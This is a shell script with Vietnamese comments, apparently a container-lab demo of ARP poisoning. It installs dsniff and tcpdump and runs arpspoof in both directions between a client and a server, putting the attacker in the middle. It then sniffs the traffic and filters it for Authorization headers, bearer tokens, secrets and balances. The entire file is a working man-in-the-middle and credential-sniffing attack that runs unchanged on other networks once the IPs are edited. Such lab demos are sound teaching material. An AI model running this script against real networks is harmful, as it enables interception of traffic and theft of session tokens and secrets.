#!/bin/sh
# Chạy script này BÊN TRONG container arp-attacker
# docker exec -it arp-attacker sh attack.sh

SERVER_IP="10.10.0.10"
CLIENT_IP="10.10.0.20"

echo ""
echo "════════════════════════════════════════════"
echo "   ARP POISONING DEMO — ATTACKER SIDE"
echo "════════════════════════════════════════════"

# ── Bước 1: cài tool ──────────────────────────────────────────────
echo ""
echo "[1/4] Cài arpspoof và tcpdump..."
apt-get update -qq && apt-get install -y -qq dsniff tcpdump

# ── Bước 2: xem ARP cache hiện tại (chưa poison) ─────────────────
echo ""
echo "[2/4] ARP cache hiện tại (chưa bị poison):"
arp -n

# ── Bước 3: bật IP forwarding ─────────────────────────────────────
echo ""
echo "[3/4] Kiểm tra IP forwarding..."
echo "     ip_forward = $(cat /proc/sys/net/ipv4/ip_forward)"

# ── Bước 4: gửi ARP Reply giả liên tục ───────────────────────────
echo ""
echo "[4/4] Bắt đầu ARP Poisoning..."
echo "     → Nói với client  ($CLIENT_IP): MAC của server là của TÔI"
echo "     → Nói với server  ($SERVER_IP): MAC của client là của TÔI"
echo ""

# Gửi ARP Reply giả cho cả 2 phía (chạy ngầm)
arpspoof -i eth0 -t "$CLIENT_IP" "$SERVER_IP" > /dev/null 2>&1 &
SPOOF1=$!
arpspoof -i eth0 -t "$SERVER_IP" "$CLIENT_IP" > /dev/null 2>&1 &
SPOOF2=$!

echo "✅  Poisoning đang chạy (PID $SPOOF1, $SPOOF2)"
echo ""
echo "════════════════════════════════════════════"
echo "   NGHE LÉN TRAFFIC (tcpdump)"
echo "   Ctrl+C để dừng"
echo "════════════════════════════════════════════"
echo ""

# Sniff và in ra những dòng có thông tin nhạy cảm
tcpdump -i eth0 -A -s 0 -l "tcp port 3000" 2>/dev/null \
  | grep --line-buffered -E \
    "(Authorization|Bearer|token|secret|signing|profile|balance|GET|HTTP)"

# Cleanup khi Ctrl+C
trap "kill $SPOOF1 $SPOOF2 2>/dev/null; echo 'Stopped.'" INT TERM
wait
